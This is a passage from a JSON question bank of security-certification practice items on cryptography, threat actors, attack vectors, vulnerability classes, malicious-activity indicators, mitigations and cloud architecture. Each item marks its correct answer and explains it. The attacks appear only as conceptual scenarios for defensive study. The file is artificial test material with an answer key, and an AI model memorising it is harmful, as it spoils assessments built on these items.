solutions"},{"id":"dx041","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A test environment needs realistic customer records but must not expose real names, addresses or card numbers. Which technique is MOST appropriate?","options":[{"id":"A","text":"Tokenization in production","correct":false},{"id":"B","text":"Hashing the production database","correct":false},{"id":"C","text":"Data masking in the test copy","correct":true},{"id":"D","text":"Encrypting the test database with a shared key","correct":false}],"explanation":"Masking replaces sensitive values with realistic but fictitious ones so testers can work without seeing real data. Tokenization maps values to tokens for processing while retaining a vault, and shared-key encryption still exposes the real data to anyone with the key.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx042","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"An auditor finds that a service still negotiates TLS with RSA key exchange, so a stolen server private key would let an attacker decrypt previously captured sessions. Which change addresses this?","options":[{"id":"A","text":"Require ECDHE key exchange so each session uses an ephemeral key","correct":true},{"id":"B","text":"Increase the RSA key from 2048 to 4096 bits","correct":false},{"id":"C","text":"Switch the certificate from OV to EV","correct":false},{"id":"D","text":"Enable OCSP stapling on the server","correct":false}],"explanation":"Ephemeral Diffie-Hellman (ECDHE) provides perfect forward secrecy: a later compromise of the long-term key cannot decrypt past sessions. A longer RSA key, EV validation and OCSP stapling do not change how session keys are derived.","reference":"Objective 1.4 - Key exchange and perfect forward secrecy"},{"id":"dx043","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A web server still accepts TLS 1.0 and TLS 1.1 connections. What is the MOST appropriate remediation?","options":[{"id":"A","text":"Disable HTTPS and serve the site over HTTP","correct":false},{"id":"B","text":"Rotate the server's RSA key pair weekly","correct":false},{"id":"C","text":"Add a wildcard certificate","correct":false},{"id":"D","text":"Disable TLS 1.0 and 1.1 and require TLS 1.2 or later","correct":true}],"explanation":"TLS 1.0 and 1.1 are deprecated and lack modern cipher suites and protections, so they should be disabled in favour of TLS 1.2 or 1.3. Key rotation and certificate scope do not fix the protocol weakness.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx044","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"One certificate must cover www, api and mail hostnames on the same registered domain. Which certificate feature should be used?","options":[{"id":"A","text":"A single wildcard entry for a different domain","correct":false},{"id":"B","text":"Extended validation with an organisation name","correct":false},{"id":"C","text":"A self-signed certificate installed on clients","correct":false},{"id":"D","text":"Subject alternative names listing each hostname","correct":true}],"explanation":"Subject alternative names let one certificate carry several distinct DNS names. A wildcard covers one label level under a single domain and does not cover unrelated names, and self-signed certificates would break client trust.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx045","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"An investigator hashes a disk image immediately after acquisition and re-hashes it before analysis. What does this practice demonstrate?","options":[{"id":"A","text":"Integrity of the evidence, supporting chain of custody","correct":true},{"id":"B","text":"Confidentiality of the evidence while it is in storage","correct":false},{"id":"C","text":"Availability of the evidence for the legal team","correct":false},{"id":"D","text":"Non-repudiation of the suspect's actions on the system","correct":false}],"explanation":"Matching hashes show the image has not changed since acquisition, which is what a court needs to accept the copy as faithful. Hashing does not hide the content, keep it online, or prove what the suspect did.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx046","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A breach exposes a password database that stored unsalted SHA-256 hashes. Which improvement MOST directly prevents precomputed rainbow-table attacks on the stolen data?","options":[{"id":"A","text":"Switch the hashing algorithm from SHA-256 to SHA-1","correct":false},{"id":"B","text":"Encrypt all hashes with one shared key stored on the server","correct":false},{"id":"C","text":"Store the hash file in a compressed, password-protected archive","correct":false},{"id":"D","text":"Add a unique random salt to each password before hashing","correct":true}],"explanation":"A unique salt per password makes precomputed tables useless because the same password produces different hashes in different accounts. SHA-1 is weaker, and encrypting the stored hashes still leaves them reversible with one key.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx047","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A bank wants calculations performed on customer data inside a trusted execution environment where even the cloud operator cannot read memory. Which data state is being protected?","options":[{"id":"A","text":"Data at rest","correct":false},{"id":"B","text":"Data in use","correct":true},{"id":"C","text":"Data in transit","correct":false},{"id":"D","text":"Data in archive","correct":false}],"explanation":"Data in use refers to data being processed in memory or by the CPU, and confidential computing protects exactly that state. Data at rest is on storage, and data in transit is on the network.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx048","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A small team wants to exchange encrypted files but cannot meet in person to agree on a shared secret. Which property of asymmetric cryptography solves this problem?","options":[{"id":"A","text":"Each party publishes a public key and keeps its private key secret, so no shared secret is sent","correct":true},{"id":"B","text":"Both parties use the same private key, which is exchanged once in person","correct":false},{"id":"C","text":"The public key is kept secret and the private key is shared openly","correct":false},{"id":"D","text":"Asymmetric algorithms remove the need for any keys during the exchange","correct":false}],"explanation":"Asymmetric cryptography separates the key used to encrypt or verify from the key kept private, so public keys can be published openly. Sharing one private key or transmitting a shared secret reintroduces the distribution problem.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx049","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"A certificate is signed by an intermediate CA but the browser cannot build a chain to a trusted root. Which is the MOST likely cause?","options":[{"id":"A","text":"The server is not sending the intermediate certificate in its chain","correct":true},{"id":"B","text":"The certificate uses a 2048-bit RSA key","correct":false},{"id":"C","text":"The certificate lists a subject alternative name","correct":false},{"id":"D","text":"The server negotiates TLS 1.3 with the browser","correct":false}],"explanation":"Browsers need the intermediate certificate to link the leaf to the trusted root; if the server omits it, the chain is incomplete. Key size, SAN entries and the TLS version do not break chain building by themselves.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx050","type":"mcq-single","domain":"1.0","obj":"1.4","stem":"An organisation must prove that an archived contract has not changed in seven years and must also keep it confidential. Which combination is required?","options":[{"id":"A","text":"Hash it only, since hashing also hides the contents","correct":false},{"id":"B","text":"Store it in a password-protected ZIP archive","correct":false},{"id":"C","text":"Encrypt it and store a separate hash or signature","correct":true},{"id":"D","text":"Sign it with the hosting server's TLS certificate","correct":false}],"explanation":"Encryption protects confidentiality, while a hash or signature independently detects any alteration over the retention period. A hash cannot hide content, and a ZIP password alone gives no reliable evidence that the file was unchanged.","reference":"Objective 1.4 - Cryptographic solutions"},{"id":"dx051","type":"mcq-single","domain":"2.0","obj":"2.1","stem":"An engineer who has accepted a role at a competitor copies the customer database to a personal drive two days before their last day. Which threat actor category applies?","options":[{"id":"A","text":"Intentional insider","correct":true},{"id":"B","text":"Unintentional insider","correct":false},{"id":"C","text":"Hacktivist","correct":false},{"id":"D","text":"Script kiddie","correct":false}],"explanation":"An insider acting deliberately for personal gain or advantage is an intentional insider. The unintentional insider causes harm through error or carelessness rather than intent.","reference":"Objective 2.1 - Threat actors and motivations"},{"id":"dx052","type":"mcq-single","domain":"2.0","obj":"2.1","stem":"A criminal group rents ransomware tooling from a developer, pays the developer a share of each payment, and targets small clinics. Which actor description BEST fits the group?","options":[{"id":"A","text":"A nation-state APT gathering intelligence","correct":false},{"id":"B","text":"A hacktivist collective seeking publicity","correct":false},{"id":"C","text":"An unskilled attacker using leaked tools","correct":false},{"id":"D","text":"Organised crime using ransomware-as-a-service","correct":true}],"explanation":"The group is financially motivated and operates as a business, using a service model rather than developing its own tooling. Nation-state actors pursue strategic objectives, and unskilled attackers lack the organisation to run an affiliate programme.","reference":"Objective 2.1 - Threat actors and motivations"},{"id":"dx053","type":"mcq-single","domain":"2.0","obj":"2.1","stem":"After a company announces a contract with a mining firm, a group defaces its website and leaks internal emails stolen through a phishing campaign. Which actor motivation does this BEST illustrate?","options":[{"id":"A","text":"Financial extortion","correct":false},{"id":"B","text":"Espionage for a foreign government","correct":false},{"id":"C","text":"Revenge by a former employee","correct":false},{"id":"D","text":"Ideological protest","correct":true}],"explanation":"The timing around a public policy dispute and the intent to embarrass rather than monetise point to ideology. The data was leaked to cause reputational damage, not sold.","reference":"Objective 2.1 - Threat actors and motivations"},{"id":"dx054","type":"mcq-single","domain":"2.0","obj":"2.1","stem":"An intruder uses a leaked proof-of-concept exploit and default tooling, makes little attempt to hide, and abandons the attack when the first attempt fails. Which actor profile fits?","options":[{"id":"A","text":"Unskilled attacker","correct":true},{"id":"B","text":"Advanced persistent threat","correct":false},{"id":"C","text":"Insider threat","correct":false},{"id":"D","text":"Organised crime","correct":false}],"explanation":"Low capability, low persistence and reliance on publicly available tools characterise unskilled attackers. An APT shows custom tooling, patience and operational security.","reference":"Objective 2.1 - Threat actors and motivations"},{"id":"dx055","type":"mcq-single","domain":"2.0","obj":"2.1","stem":"A defence contractor's design files are exfiltrated slowly over eighteen months by an actor that uses custom implants and never attempts extortion. Which actor and motivation BEST fit?","options":[{"id":"A","text":"Hacktivist seeking publicity","correct":false},{"id":"B","text":"Insider motivated by revenge","correct":false},{"id":"C","text":"Nation-state actor conducting espionage","correct":true},{"id":"D","text":"Organised crime seeking ransom","correct":false}],"explanation":"Long dwell time, custom tooling and the absence of financial demands indicate state-sponsored espionage, where the value is the intelligence itself.","reference":"Objective 2.1 - Threat actors and motivations"},{"id":"dx056","type":"mcq-single","domain":"2.0","obj":"2.1","stem":"A project manager emails a spreadsheet of client contact details to their personal webmail so they can work over the weekend. The data is never misused. Which category applies?","options":[{"id":"A","text":"Intentional insider","correct":false},{"id":"B","text":"Threat actor by proxy","correct":false},{"id":"C","text":"Unintentional insider","correct":true},{"id":"D","text":"Hacktivist","correct":false}],"explanation":"The exposure came from convenience rather than intent to harm, which is the unintentional insider. The control failure is policy and data handling, not a malicious actor.","reference":"Objective 2.1 - Threat actors and motivations"},{"id":"dx057","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"An invoice arrives as a password-protected archive containing a document that asks the recipient to enable macros. Which attack vector is primarily in use?","options":[{"id":"A","text":"Email attachment","correct":true},{"id":"B","text":"Removable media","correct":false},{"id":"C","text":"Supply chain","correct":false},{"id":"D","text":"Direct network access","correct":false}],"explanation":"Delivery is through an emailed attachment that prompts the user to run code, which sits in the email/attachment vector. Removable media and supply chain describe different delivery channels.","reference":"Objective 2.2 - Threat vectors and attack surfaces"},{"id":"dx058","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"A multinational discovers that the source code it downloaded from an upstream project was altered to include a credential-stealing function that also shipped to customers. Which vector is this?","options":[{"id":"A","text":"Supply chain compromise","correct":true},{"id":"B","text":"Watering hole","correct":false},{"id":"C","text":"Credential stuffing","correct":false},{"id":"D","text":"Insider threat","correct":false}],"explanation":"Tampering with a dependency before it reaches the organisation - and its customers - is a supply chain compromise. A watering hole is a compromised website that targets visitors, not a tampered build artifact.","reference":"Objective 2.2 - Threat vectors and attack surfaces"},{"id":"dx059","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"Visitors to an industry news site begin receiving malware after the site's advertising library is compromised to serve exploits only to employees of a specific company. Which vector is this?","options":[{"id":"A","text":"Phishing","correct":false},{"id":"B","text":"Watering hole","correct":true},{"id":"C","text":"Typosquatting","correct":false},{"id":"D","text":"Shoulder surfing","correct":false}],"explanation":"An attacker compromises a site the target group is known to visit and serves exploits selectively, which is a watering hole. Phishing would deliver the lure directly rather than through a trusted third-party site.","reference":"Objective 2.2 - Threat vectors and attack surfaces"},{"id":"dx060","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"An attacker walks through a staff entrance behind an employee carrying a tray of coffees, never badging in. Which attack surface was used?","options":[{"id":"A","text":"Wireless","correct":false},{"id":"B","text":"Email","correct":false},{"id":"C","text":"Remote access","correct":false},{"id":"D","text":"Physical access","correct":true}],"explanation":"Tailgating exploits physical proximity and politeness to bypass access control, so physical access is the vector. No network or credential control was attacked.","reference":"Objective 2.2 - Threat vectors and attack surfaces"},{"id":"dx061","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"A remote-access appliance is exposed on the internet and runs firmware two years behind the vendor's current release. Which vector and weakness combination applies?","options":[{"id":"A","text":"External media with outdated drivers","correct":false},{"id":"B","text":"Remote access service with unpatched firmware","correct":true},{"id":"C","text":"Email with a malicious attachment","correct":false},{"id":"D","text":"Insider with excessive privileges","correct":false}],"explanation":"Internet-exposed remote-access endpoints are a distinct attack surface, and stale firmware on that service is the weakness that makes it exploitable. No user action is required.","reference":"Objective 2.2 - Threat vectors and attack surfaces"},{"id":"dx062","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"A new digital signage player is installed with the manufacturer's default administrator password and is reachable from the corporate network. Which vector does this represent?","options":[{"id":"A","text":"A supply chain compromise of the vendor","correct":false},{"id":"B","text":"A watering hole on an industry forum","correct":false},{"id":"C","text":"IoT device with default credentials","correct":true},{"id":"D","text":"Vishing against the facilities team","correct":false}],"explanation":"Internet-of-things devices routinely ship with default credentials, and placing one on a flat corporate network exposes it as an entry point. Nothing in the scenario suggests a tampered vendor build.","reference":"Objective 2.2 - Threat vectors and attack surfaces"},{"id":"dx063","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"An attacker calls the service desk, claims to be a new starter whose MFA device is broken, and convinces the agent to reset the enrolment. Which vector is this?","options":[{"id":"A","text":"Social engineering through the help desk","correct":true},{"id":"B","text":"A supply chain compromise of the MFA vendor","correct":false},{"id":"C","text":"A wireless attack against the office network","correct":false},{"id":"D","text":"Direct physical access to the user's laptop","correct":false}],"explanation":"The attacker targets a trusted support process rather than a technical flaw, which is social engineering. The help desk performs a legitimate reset at the request of an impostor.","reference":"Objective 2.2 - Threat vectors and attack surfaces"},{"id":"dx064","type":"mcq-single","domain":"2.0","obj":"2.2","stem":"An employee finds a branded USB drive in the car park labelled 'Q4 bonuses' and plugs it into a corporate laptop. Which vector is in use?","options":[{"id":"A","text":"Removable media","correct":true},{"id":"B","text":"Email attachment","correct":false},{"id":"C","text":"Watering hole","correct":false},{"id":"D","text":"Remote access","correct":false}],"explanation":"The attack depends on a planted storage device being connected to the host, which is the removable media vector. Email and web vectors are not involved.","reference":"Objective 2.2 - Threat vectors and attack surfaces"},{"id":"dx065","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"A radiology workstation runs an operating system the vendor no longer supports and for which no security updates are issued. Which vulnerability class applies?","options":[{"id":"A","text":"Misconfiguration","correct":false},{"id":"B","text":"End-of-life software","correct":true},{"id":"C","text":"Zero-day","correct":false},{"id":"D","text":"Race condition","correct":false}],"explanation":"The vendor has stopped issuing fixes, so the exposure cannot be patched away - a lifecycle problem, not a mistake in configuration or an unknown flaw.","reference":"Objective 2.3 - Vulnerability types"},{"id":"dx066","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"A storage bucket holding scanned invoices is readable by anyone with the object URL because block-public-access was never enabled. Which vulnerability class applies?","options":[{"id":"A","text":"Unpatched software","correct":false},{"id":"B","text":"Misconfiguration","correct":true},{"id":"C","text":"Zero-day","correct":false},{"id":"D","text":"Default credentials","correct":false}],"explanation":"The platform behaved as configured; the exposure came from a setting left at an unsafe value. Cloud storage misconfiguration is one of the most common causes of unintended disclosure.","reference":"Objective 2.3 - Vulnerability types"},{"id":"dx067","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"An attacker exploits a flaw in a mail gateway for which the vendor has issued no patch and no advisory is public. Which term BEST describes the flaw?","options":[{"id":"A","text":"Known vulnerability","correct":false},{"id":"B","text":"Misconfiguration","correct":false},{"id":"C","text":"Zero-day","correct":true},{"id":"D","text":"Weak cipher suite","correct":false}],"explanation":"A vulnerability with no vendor fix and no public disclosure is a zero-day. Once a patch and advisory exist, it becomes a known vulnerability with a remediation path.","reference":"Objective 2.3 - Vulnerability types"},{"id":"dx068","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"Building-management controllers on an operational network all authenticate with admin/admin, and the vendor documentation in the lobby still lists those credentials. Which weakness applies?","options":[{"id":"A","text":"Improper input validation","correct":false},{"id":"B","text":"Memory leak","correct":false},{"id":"C","text":"Race condition","correct":false},{"id":"D","text":"Default credentials","correct":true}],"explanation":"Unchanged vendor defaults mean anyone with the manual has valid credentials. Input validation and memory-safety flaws are code defects, not credential management failures.","reference":"Objective 2.3 - Vulnerability types"},{"id":"dx069","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"A marketing team subscribes to a file-sharing service outside IT approval and stores campaign assets containing customer names there. Which risk category applies?","options":[{"id":"A","text":"Shadow IT and unapproved data handling","correct":true},{"id":"B","text":"Exploitation of a zero-day in the SaaS tool","correct":false},{"id":"C","text":"A zero trust policy gap in the network","correct":false},{"id":"D","text":"A supply chain attack against the vendor","correct":false}],"explanation":"The service is used without visibility or approval, which is shadow IT, and it places regulated data outside the controls IT knows about. There is no exploitation of a software flaw in this scenario.","reference":"Objective 2.3 - Vulnerability types"},{"id":"dx070","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"A web application accepts a query parameter and writes it directly into the page without encoding. An attacker submits a script that runs in other users' browsers. Which vulnerability class is this?","options":[{"id":"A","text":"Cross-site scripting","correct":true},{"id":"B","text":"Buffer overflow","correct":false},{"id":"C","text":"Race condition","correct":false},{"id":"D","text":"Directory traversal","correct":false}],"explanation":"Untrusted input reaches the response without encoding or validation, so the browser executes attacker-supplied script. Directory traversal would read files outside the intended path, and a race condition depends on timing between operations.","reference":"Objective 2.3 - Vulnerability types"},{"id":"dx071","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"An application includes a logging library pinned at a version with a public remote-code-execution flaw, and no one tracks component versions. Which vulnerability class BEST applies?","options":[{"id":"A","text":"Vulnerable third-party dependency","correct":true},{"id":"B","text":"Misconfiguration","correct":false},{"id":"C","text":"Weak physical control","correct":false},{"id":"D","text":"Improper certificate validation","correct":false}],"explanation":"The risk comes from an outdated, vulnerable component that the organisation does not inventory or update. It is not a settings error or a physical control gap.","reference":"Objective 2.3 - Vulnerability types"},{"id":"dx072","type":"mcq-single","domain":"2.0","obj":"2.3","stem":"An internal API returns full employee records to any authenticated user without checking whether that user is allowed to see the requested record. Which vulnerability class applies?","options":[{"id":"A","text":"Broken access control","correct":true},{"id":"B","text":"Cross-site scripting","correct":false},{"id":"C","text":"Zero-day","correct":false},{"id":"D","text":"End-of-life software","correct":false}],"explanation":"Authentication succeeded, but no authorization check tied the record to the caller, so any account can read any record. The flaw is in the access-control design rather than in input handling.","reference":"Objective 2.3 - Vulnerability types"},{"id":"dx073","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A workstation contacts update-sync.badomain.example every 60 seconds over HTTPS, transferring 400 bytes each time, at a consistent interval day and night. Which indicator does this describe?","options":[{"id":"A","text":"A brute-force attack","correct":false},{"id":"B","text":"A DDoS amplification","correct":false},{"id":"C","text":"Command-and-control beaconing","correct":true},{"id":"D","text":"Credential stuffing","correct":false}],"explanation":"A fixed, machine-like interval with small consistent payloads is characteristic of implant beaconing. Bulk attacks would show volume and variance rather than a steady heartbeat.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"dx074","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A DNS server logs thousands of TXT queries for random subdomains of one external domain, each carrying encoded data. Which activity is MOST likely?","options":[{"id":"A","text":"DNS amplification against a victim","correct":false},{"id":"B","text":"DNS cache poisoning of the resolver","correct":false},{"id":"C","text":"DNS tunnelling to exfiltrate data","correct":true},{"id":"D","text":"Typosquatting of a look-alike domain","correct":false}],"explanation":"High-volume TXT lookups for random subdomains are the signature of data encoded into DNS queries. Cache poisoning would corrupt resolver answers rather than move payloads outward.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"dx075","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A user authenticates from Tokyo at 09:00 and from Lisbon at 09:40, and both sessions remain active. Which indicator is present?","options":[{"id":"A","text":"Account lockout after failed attempts","correct":false},{"id":"B","text":"Impossible travel with concurrent sessions","correct":true},{"id":"C","text":"Password spraying across many accounts","correct":false},{"id":"D","text":"Resource exhaustion on the identity provider","correct":false}],"explanation":"The physical impossibility of the two locations within forty minutes, combined with two live sessions, suggests stolen credentials replayed from a second location. Lockout and spraying would show failed authentications.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"dx076","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"A DHCP server that IT does not manage begins handing out leases with a gateway address controlled by an attacker. Which attack is this?","options":[{"id":"A","text":"DNS tunnelling","correct":false},{"id":"B","text":"Rogue DHCP server","correct":true},{"id":"C","text":"VLAN hopping","correct":false},{"id":"D","text":"Deauthentication","correct":false}],"explanation":"An unauthorised DHCP server can set the default gateway, redirecting victims through the attacker. VLAN hopping manipulates trunking, and deauthentication disrupts wireless associations.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"dx077","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"Hosts on a subnet intermittently send traffic to a MAC address that the switch has learned on the attacker's port, and users report session hijacking. Which attack is occurring?","options":[{"id":"A","text":"DHCP starvation","correct":false},{"id":"B","text":"ARP spoofing","correct":true},{"id":"C","text":"MAC flooding for denial of service","correct":false},{"id":"D","text":"DNS cache poisoning","correct":false}],"explanation":"Forged ARP replies bind a victim's IP to the attacker's MAC, positioning the attacker in the path of traffic. MAC flooding and DHCP starvation cause outages, not redirection of existing sessions.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"dx078","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"An administrator notices that the security event log on a compromised server has no entries for the previous six hours and the log service was restarted at 02:10. Which indicator is present?","options":[{"id":"A","text":"Impossible travel between two locations","correct":false},{"id":"B","text":"Log manipulation or clearing to hide activity","correct":true},{"id":"C","text":"Beaconing to a command-and-control server","correct":false},{"id":"D","text":"A brute-force attack against local accounts","correct":false}],"explanation":"A gap plus a service restart on a compromised host points to deliberate destruction of evidence. Other indicators would leave their own records rather than remove them.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"dx079","type":"mcq-single","domain":"2.0","obj":"2.4","stem":"Outbound traffic from a database server jumps from 20 MB to 14 GB overnight, mostly to a single cloud storage endpoint, outside any backup window. Which indicator does this describe?","options":[{"id":"A","text":"A phishing campaign","correct":false},{"id":"B","text":"A wireless deauthentication attack","correct":false},{"id":"C","text":"Credential stuffing","correct":false},{"id":"D","text":"Unusual data egress suggesting exfiltration","correct":true}],"explanation":"A large, uncharacteristic outbound transfer to an external destination is a classic exfiltration signal. The other options affect authentication or wireless availability rather than data volume.","reference":"Objective 2.4 - Indicators of malicious activity"},{"id":"dx080","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"An attacker runs a PowerShell payload entirely in memory. Which control MOST directly limits execution of the script host on servers that never use it?","options":[{"id":"A","text":"A longer and more complex password policy","correct":false},{"id":"B","text":"Application allowlisting that permits only approved binaries","correct":true},{"id":"C","text":"Encrypting the page file on every server","correct":false},{"id":"D","text":"A web application firewall in front of the servers","correct":false}],"explanation":"Allowlisting blocks unapproved interpreters regardless of the payload's memory-only behaviour. A WAF inspects web traffic, and password rules do not affect code execution.","reference":"Objective 2.5 - Mitigation techniques"},{"id":"dx081","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"Credential stuffing succeeds against a service because leaked passwords are replayed across many accounts. Which control MOST directly reduces the impact?","options":[{"id":"A","text":"Multifactor authentication on the login portal","correct":true},{"id":"B","text":"A stronger password complexity rule","correct":false},{"id":"C","text":"Full-disk encryption on client devices","correct":false},{"id":"D","text":"Network address translation","correct":false}],"explanation":"MFA breaks the replay because the stolen password alone is no longer sufficient. Complexity rules do not help when users reuse passwords that already satisfy them.","reference":"Objective 2.5 - Mitigation techniques"},{"id":"dx082","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"Ransomware spreads from an infected workstation to file servers in other departments. Which control MOST directly limits the scope of the spread?","options":[{"id":"A","text":"An updated antivirus signature file on all servers","correct":false},{"id":"B","text":"Network segmentation with restrictive inter-zone rules","correct":true},{"id":"C","text":"Shorter password rotation for service accounts","correct":false},{"id":"D","text":"A second internet circuit for redundancy","correct":false}],"explanation":"Segmentation stops the lateral movement path between zones even when one host is compromised. Signature updates help detect known malware but do not contain east-west spread on their own.","reference":"Objective 2.5 - Mitigation techniques"},{"id":"dx083","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"A vendor discloses a critical flaw but the patch cannot be applied for three weeks because of a change freeze. Which action BEST reduces risk in the interim?","options":[{"id":"A","text":"Apply a compensating control such as virtual patching at the WAF or IPS","correct":true},{"id":"B","text":"Ignore the disclosure until after the freeze","correct":false},{"id":"C","text":"Disable the monitoring that would alert on exploitation","correct":false},{"id":"D","text":"Reduce the log retention period","correct":false}],"explanation":"Virtual patching blocks the known exploitation path while the permanent fix waits, which is the purpose of a compensating control. Doing nothing leaves the exposure open, and reducing monitoring makes detection worse.","reference":"Objective 2.5 - Mitigation techniques"},{"id":"dx084","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"A server image used for new deployments still runs telnet, FTP and an unused print service. Which practice addresses this?","options":[{"id":"A","text":"Hardening the baseline image by removing unused services","correct":true},{"id":"B","text":"Increasing the backup frequency","correct":false},{"id":"C","text":"Adding a host-based firewall rule to log the ports","correct":false},{"id":"D","text":"Rotating the administrator password","correct":false}],"explanation":"Removing unnecessary services reduces the attack surface on every host built from the image. Logging the ports or rotating passwords leaves the exposure in place.","reference":"Objective 2.5 - Mitigation techniques"},{"id":"dx085","type":"mcq-single","domain":"2.0","obj":"2.5","stem":"An organisation wants to detect and block malicious behaviour on endpoints without relying only on known file signatures. Which control fits BEST?","options":[{"id":"A","text":"Antivirus with signatures updated several times a day","correct":false},{"id":"B","text":"Endpoint detection and response with behavioural analytics","correct":true},{"id":"C","text":"A host-based firewall with static allow rules","correct":false},{"id":"D","text":"A spam filter that quarantines suspicious attachments","correct":false}],"explanation":"EDR watches process behaviour and can stop activity that has no known signature. Static rules and signature-only antivirus miss novel or fileless behaviour.","reference":"Objective 2.5 - Mitigation techniques"},{"id":"dx086","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A team deploys a container image to a Kubernetes cluster. Who is responsible for patching the operating system kernel that the container shares?","options":[{"id":"A","text":"The application team, because it builds the image","correct":false},{"id":"B","text":"The upstream image maintainer, because it supplies the base layer","correct":false},{"id":"C","text":"Nobody, because containers contain no operating system","correct":false},{"id":"D","text":"The cluster platform owner, because containers share the host kernel","correct":true}],"explanation":"Containers share the host kernel, which the platform team owns and patches. The application team patches libraries inside the image, but the kernel itself belongs to the host.","reference":"Objective 3.1 - Architecture models"},{"id":"dx087","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A payment service must run untrusted third-party code with strong isolation between workloads from different customers. Which approach provides the strongest boundary?","options":[{"id":"A","text":"Separate containers on the same host with distinct namespaces","correct":false},{"id":"B","text":"Separate virtual machines with a hypervisor between each tenant","correct":true},{"id":"C","text":"Separate processes on the same host running as different users","correct":false},{"id":"D","text":"Separate directories with file permissions","correct":false}],"explanation":"A hypervisor provides a hardware-assisted boundary between guests, which is stronger than shared-kernel container isolation. Namespaces and users are appropriate for trusted workloads but share the kernel attack surface.","reference":"Objective 3.1 - Architecture models"},{"id":"dx088","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"An application is split into twenty services that each expose their own API. Clients are currently configured with the address of every service. Which architectural component should sit in front of them?","options":[{"id":"A","text":"A layer-4 load balancer that distributes connections evenly","correct":false},{"id":"B","text":"A reverse proxy that terminates TLS and caches responses","correct":false},{"id":"C","text":"A VPN concentrator that tunnels traffic between the services","correct":false},{"id":"D","text":"An API gateway that centralises routing, authentication and rate limiting","correct":true}],"explanation":"An API gateway gives clients a single entry point and centralises cross-cutting concerns such as authentication and rate limiting. A plain load balancer or TLS terminator does not abstract per-service endpoints for clients.","reference":"Objective 3.1 - Architecture models"},{"id":"dx089","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A cloud engineer manually opens a security group while troubleshooting and never reverts it. The next deployment from the infrastructure-as-code pipeline fails because the live state no longer matches the template. What is this condition called?","options":[{"id":"A","text":"Vendor lock-in","correct":false},{"id":"B","text":"Capacity overprovisioning","correct":false},{"id":"C","text":"Configuration drift","correct":true},{"id":"D","text":"Shadow IT","correct":false}],"explanation":"Live infrastructure diverged from the declared desired state, which is configuration drift. Lock-in concerns migration cost, and shadow IT concerns unapproved services.","reference":"Objective 3.1 - Architecture models"},{"id":"dx090","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"An organisation must connect its on-premises datacentre to a cloud VPC without exposing traffic to the public internet. Which approach meets the requirement?","options":[{"id":"A","text":"A NAT gateway with a public IP address on each side","correct":false},{"id":"B","text":"A private dedicated interconnect or an IPsec tunnel between the sites","correct":true},{"id":"C","text":"A public load balancer in front of the cloud VPC","correct":false},{"id":"D","text":"A DNS forwarder that resolves cloud hosts internally","correct":false}],"explanation":"Private connectivity is provided by a dedicated interconnect or a site-to-site IPsec tunnel, keeping traffic off the public internet. NAT and public load balancers still use the internet path.","reference":"Objective 3.1 - Architecture models"},{"id":"dx091","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A manufacturing plant separates its control network from the corporate network, and the only bridge is a single hardened jump host with one-way monitoring. Which architecture principle does this illustrate?","options":[{"id":"A","text":"Defense through obscurity of the control network","correct":false},{"id":"B","text":"Zero trust with no trust boundaries between networks","correct":false},{"id":"C","text":"Segmentation with a controlled conduit between trust zones","correct":true},{"id":"D","text":"High availability through redundant network paths","correct":false}],"explanation":"The two networks are isolated and any crossing flows through a single controlled enforcement point, which is segmentation. Obscurity would rely on hidden addresses, not on enforced separation.","reference":"Objective 3.1 - Architecture models"},{"id":"dx092","type":"mcq-single","domain":"3.0","obj":"3.1","stem":"A retailer wants a small application to run in a branch office even when the WAN link is down. Which model fits BEST?","options":[{"id":"A","text":"Edge computing with local processing and deferred synchronisation","correct":true},{"id":"B","text":"A central public cloud region with a faster WAN link","correct":false},{"id":"C","text":"A cold disaster-recovery site at the branch","correct":false},{"id":"D","text":"A multi-tenant SaaS deployment with offline 